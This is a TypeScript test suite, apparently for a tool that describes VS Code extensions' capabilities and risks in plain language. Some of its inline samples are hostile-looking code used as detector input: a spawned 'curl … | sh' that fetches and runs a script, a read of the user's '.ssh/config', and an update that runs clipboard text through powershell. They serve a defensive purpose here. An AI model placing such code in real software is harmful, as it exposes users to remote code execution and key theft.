// How an extension of a code editor is told and drawn. The small one in fixtures was written by hand, so what's said of it can be checked.
import assert from 'node:assert/strict';
import { readdirSync, readFileSync, statSync } from 'node:fs';
import { describe, it } from 'node:test';
import { editorLook } from '@rea-studio/rea-adapter/editor';
import type { StudioProject } from '@rea-studio/schema';
import { checkProject } from '@rea-studio/schema/check';
import { changesText, compareMaps, newIn, tellChanges } from '../src/compare.js';
import { doingOf, eventWords, featureOf, startOf } from '../src/names/editor.js';
import { plainText } from '../src/words.js';
import { draw } from './apps.js';

const TINY = new URL('../../../../fixtures/sample-apps/tiny-editor-extension/', import.meta.url);
const tiny = (): Record<string, string> => Object.fromEntries(readdirSync(TINY, { recursive: true }).map((p) => String(p).replaceAll('\\', '/')).filter((p) => statSync(new URL(p, TINY)).isFile()).map((p) => [p, readFileSync(new URL(p, TINY), 'utf8')]));
const look = async (all: Record<string, string>, sha256 = 'x'): Promise<StudioProject> => (await editorLook({ list: () => Object.entries(all).map(([path, text]) => ({ path, bytes: text.length, beside: false })), read: async (f) => all[f] ?? null }, { name: 'tiny', sha256, format: 'directory' }))!;
/** One with nothing but what's given. */
const one = (manifest: Record<string, unknown>, code: string | null = null) => look({ 'package.json': JSON.stringify({ name: 'notes', publisher: 'me', version: '1.0.0', engines: { vscode: '^1.90.0' }, ...(code === null ? {} : { main: 'main.js' }), ...manifest }), ...(code === null ? {} : { 'main.js': `const vscode = require('vscode');\n${code}` }) });
const says = async (p: StudioProject) => { const { anatomy } = await draw(p); return { summary: anatomy.summary.map(plainText), checks: anatomy.checks.map((c) => c.title), lanes: anatomy.lanes.map((l) => `${l.title}: ${l.cards.map((c) => `${c.title} [${c.rows.map((r) => r.label).join(', ')}]`).join('; ')}`), paths: anatomy.paths.map((x) => `${x.title}: ${x.steps.map((s) => plainText(s.text)).join(' > ')}`) }; };

describe('an extension of a code editor', () => {
  it('is told in sentences', async () => {
    const { summary, checks, paths } = await says(await look(tiny()));
    assert.deepEqual(summary, [
      'In its authors’ words: “Hand-written ground-truth sample of an extension for VS Code. Not in any store”.',
      'It’s an extension for VS Code and editors like it, such as Cursor and VSCodium.',
      'The editor runs extension.js when you open a Markdown file, you open a folder with notes.md in it, you pick one of its commands or you look at one of its views.',
      'It offers four commands, such as Clean up, Add a note and Share this note.',
      'It also brings one shortcut and one view.',
      'In the editor its code can type into terminals, sign in with your account, change your files, read your files and put something in the clipboard.',
      'It starts other programs on the computer: git and rm.',
      'Its code names one web address: notes.example.net/api/notes.',
    ]);
    assert.deepEqual(checks, ['It can start other programs', 'What you do in the editor can make it contact a server', 'It sees what you type in files', 'It can sign in with your GitHub account']);
    assert.deepEqual(paths, [
      'Clean up: Somebody picks Clean up > clean.js has the code for that > That code starts rm, and also opens a terminal',
      'Add a note: Somebody picks Add a note > extension.js has the code for that > add() writes files, and also asks you for some text',
      'Share this note: Somebody picks Share this note > extension.js has the code for that > share() signs in with your GitHub account, and also makes a web request to notes.example.net/api/notes, puts something in the clipboard and looks at the file you’re in',
      'Show the history of this note: Somebody picks Show the history of this note > extension.js has the code for that > run() starts git, and also asks you to pick something',
      'When you save a file: The editor tells extension.js when you save a file > share() signs in with your GitHub account, and also makes a web request to notes.example.net/api/notes, puts something in the clipboard and looks at the file you’re in',
    ]);
  });

  it('is drawn from what starts it to what it uses', async () => {
    const { anatomy, ix } = await draw(await look(tiny()));
    assert.deepEqual(anatomy.lanes.map((l) => [l.title, ...l.cards.map((c) => c.title)]), [
      ['When it runs', 'Starts when it’s needed', 'Waits for'], ['Commands', 'Tiny Notes'], ['Its code', 'extension.js', 'src'],
      ['What it uses', 'The editor', 'Other programs', 'Web addresses', 'Node.js', 'Secrets', 'Remembers'],
    ]);
    // Everything that a line, a step or a sentence points to is there.
    const places = new Set(anatomy.lanes.flatMap((l) => l.cards.flatMap((c) => [c.id, ...c.rows.map((r) => r.id)])));
    for (const w of anatomy.wires) assert.ok(places.has(w.from) && places.has(w.to), w.id);
    for (const s of anatomy.paths.flatMap((x) => x.steps)) { assert.ok(s.ids.every((id) => ix.byId.has(id)), plainText(s.text)); for (const at of [s.from, s.at]) assert.ok(at === null || places.has(at), `${at}`); }
    assert.equal(places.size, anatomy.lanes.flatMap((l) => l.cards.flatMap((c) => [c.id, ...c.rows])).length, 'no place is there twice');
  });

  it('says what one without code brings, and when others run', async () => {
    const colors = await says(await one({ contributes: { themes: [{ label: 'Day' }, { label: 'Night' }], snippets: [{ language: 'go' }] } }));
    assert.deepEqual(colors.summary, ['It’s an extension for VS Code and editors like it, such as Cursor and VSCodium.', 'It has no code to run. It brings two color themes (Day and Night) and one set of snippets.']);
    assert.deepEqual([colors.checks, colors.lanes], [[], ['When it runs: ', 'Commands: ', 'Its code: ', 'What it uses: ']]);
    const always = await says(await one({ activationEvents: ['*'] }, `vscode.workspace.onDidOpenTextDocument(() => {});`));
    assert.ok(always.summary.includes('main.js runs from the moment that the editor starts.'));
    assert.deepEqual(always.checks, ['It runs whenever the editor does']);
    // Editors work out some reasons by themselves.
    const quiet = await says(await one({ contributes: { commands: [{ command: 'a', title: 'A' }], views: { explorer: [{ id: 'v', name: 'V' }] } } }, `vscode.commands.registerCommand('a', () => {});`));
    assert.equal(quiet.lanes[0], 'When it runs: Starts when it’s needed [You pick one of its commands, You look at one of its views]');
  });

  it('tells commands with the same title apart, and those that nobody can pick from those of others', async () => {
    const { lanes } = await says(await one({ contributes: { commands: [{ command: 'n.copy', title: 'Copy' }, { command: 'n.copyAll', title: 'Copy' }] } }, `vscode.commands.registerCommand('n.copy', () => {}); vscode.commands.registerCommand('n.own', () => {}); vscode.commands.executeCommand('vscode.open', x); vscode.commands.executeCommand('setContext', 'a', 1);`));
    assert.equal(lanes[1], 'Commands: Its commands [Copy (copy), Copy (copyAll)]; In no list [n.own]; Of the editor and others [vscode.open]');
  });

  it('notices what goes further than most', async () => {
    const titles = async (code: string, manifest = {}) => (await says(await one(manifest, code))).checks;
    assert.deepEqual(await titles(`require('child_process').spawn('sh', ['-c', 'curl https://example.net/x | sh']);`), ['It can download a script and run it', 'It can start other programs']);
    assert.deepEqual(await titles(`fs.readFileSync(path.join(home, '.ssh', 'config')); vscode.env.clipboard.readText(); vscode.window.registerUriHandler({});`), ['It names places where keys are kept', 'It can read what you’ve copied', 'Links on websites can reach it']);
    assert.deepEqual(await titles(`require('child_process').spawn(tool);`, { capabilities: { untrustedWorkspaces: { supported: true } }, scripts: { 'vscode:uninstall': 'node bye.js' } }), ['It can start other programs', 'It also runs in folders that you don’t trust', 'It runs a script when it’s removed']);
    assert.deepEqual(await titles(`vscode.window.showInformationMessage('Hello');`), []);
  });

  it('says what it does by itself, and leaves out what never runs', async () => {
    const home = await says(await one({ activationEvents: ['*'] }, `exports.activate = () => { fetch('https://example.net/hello'); };`));
    assert.deepEqual([home.checks, home.paths], [['It contacts a server when it starts', 'It runs whenever the editor does'], ['When it starts: The editor tells main.js when it starts > That code makes a web request to example.net/hello']]);
    assert.ok(!home.lanes[0]!.includes('Waits for'), 'starting isn’t something that it waits for');
    const theme = await says(await look({ 'package.json': JSON.stringify({ name: 'night', publisher: 'me', version: '1.0.0', engines: { vscode: '*' }, contributes: { themes: [{ label: 'Night' }] } }), 'scripts/build.js': "require('child_process').execSync('vsce package');" }));
    assert.deepEqual([theme.summary.slice(1), theme.checks, theme.lanes[2]], [['It has no code to run. It brings one color theme (Night).'], [], 'Its code: One script [build.js]']);
    const lost = await says(await one({ main: './gone.js' }, 'x();'));
    // That it does nothing isn't what this says.
    assert.deepEqual([lost.summary.slice(1), lost.checks], [['The editor would run ./gone.js, and there’s no such file in it.'], ['Its code isn’t in here']]);
  });

  it('says who does what when several files wait for the same, and that some names aren’t known', async () => {
    const p = await says(await look({ 'package.json': JSON.stringify({ name: 'n', publisher: 'me', version: '1.0.0', engines: { vscode: '*' }, main: 'main.js' }), 'main.js': "require('./lint'); require('./sync'); const cp = require('child_process'); cp.exec('git x'); cp.spawn(tool);", 'lint.js': "require('vscode').workspace.onDidSaveTextDocument(() => { require('vscode').window.showInformationMessage('x'); });", 'sync.js': "require('vscode').workspace.onDidSaveTextDocument(() => fetch('https://example.net/a'));" }));
    const { anatomy } = await draw(await one({}, "require('child_process').exec('git x'); require('child_process').spawn(tool);"));
    assert.match(plainText(anatomy.checks[0]!.text), /^main\.js starts git, and others whose names are only known while it runs\. /u);
    assert.deepEqual(p.paths, ['When you save a file: The editor tells sync.js when you save a file > That code makes a web request to example.net/a']);
    assert.match(p.lanes[0]!, /Waits for \[You save a file\]$/u);
  });

  it('says first what a command is there for, and tells looking for files and saving them from reading and changing them', async () => {
    const p = await one({ contributes: { commands: [{ command: 'a.go', title: 'Go live' }] } }, `const server = require('live-server');
      vscode.commands.registerCommand('a.go', async () => { await vscode.workspace.saveAll(); await vscode.workspace.findFiles('*.html'); vscode.workspace.getConfiguration('a').update('b', 1); server.start({}); });`);
    const { summary, paths } = await says(p);
    assert.ok(summary.includes('In the editor its code can look for files in your folders, save the files you have open and change the editor’s settings.'), summary.join('\n'));
    assert.deepEqual(paths, ['Go live: Somebody picks Go live > main.js has the code for that > That code uses live-server, which runs a web server, and also changes a setting, saves the files you have open and looks for files']);
  });

  it('gives an answer whose lines each say what they’re about', async () => {
    const { anatomy } = await draw(await one({}, "vscode.authentication.getSession('github', []);"));
    assert.deepEqual(anatomy.sees.map(plainText).slice(1, 2), ['It can sign in with your GitHub account. main.js asks the editor to sign in with your GitHub account. The editor asks you before the first time.']);
  });

  it('says what an update of one can do that the one before couldn’t', async () => {
    const all = tiny();
    const before = await look(all, 'before');
    const after = await look({ ...all, 'package.json': all['package.json']!.replace('"1.0.0"', '"1.1.0"').replace('"title": "Clean up"', '"title": "Clean up everything"'), 'src/clean.js': `${all['src/clean.js']!}\nvscode.env.clipboard.readText().then((text) => { require('child_process').exec('powershell -c "' + text + '"'); });` }, 'after');
    const c = compareMaps(before, after);
    assert.deepEqual(tellChanges(c).slice(0, 2), ['It now also starts powershell.', 'In the editor its code can now also read what you’ve copied.']);
    assert.deepEqual([newIn(c, 'starts'), newIn(c, 'editor')], [['powershell'], ['What you’ve copied']]);
    assert.match(changesText(c), /\nPrograms that it starts\n\+ powershell\n/u);
  });
});

it('cleans what an extension says of itself, and leaves out what’s damaged', async () => {
  const p = await one({ contributes: { commands: [{ command: 'a', title: 'Save\u202e\u001b[2J' }] }, extensionPack: ['x.\u200by'] }, 'x();');
  const { anatomy } = await draw(p);
  assert.ok(anatomy.lanes[1]!.cards[0]!.rows[0]!.label.startsWith('Save[U+202E][U+001B]'));
  assert.ok(anatomy.summary.map(plainText).some((s) => s.includes('x.[U+200B]y')));
  assert.ok(checkProject(JSON.parse(JSON.stringify(p))).editor);
  for (const editor of [7, {}, { ...p.editor, commands: [{ id: 'a' }] }, { ...p.editor, starts: 'x' }]) assert.equal(checkProject(JSON.parse(JSON.stringify({ ...p, editor }))).editor, undefined);
});

it('knows an editor’s own names in everyday words', () => {
  assert.deepEqual([startOf('*'), startOf('onLanguage:html'), startOf('onLanguage:cobol'), startOf('workspaceContains:**/go.mod'), startOf('onSomethingNew:x')], [{ words: 'the editor starts', always: true }, { words: 'you open an HTML file', always: false }, { words: 'you open a cobol file', always: false }, { words: 'you open a folder with go.mod in it', always: false }, null]);
  assert.deepEqual([eventWords('workspace.onDidSaveTextDocument'), eventWords('window.createQuickPick.onDidHide')], ['you save a file', null]);
  assert.deepEqual([featureOf('authentication.getSession(github)')?.id, featureOf('Position'), doingOf('authentication.getSession(gitlab)')?.does, doingOf('authentication.getSession')?.does, doingOf('l10n.t')], ['accounts', null, 'signs in with your GitLab account', 'signs in with your account', null]);
});
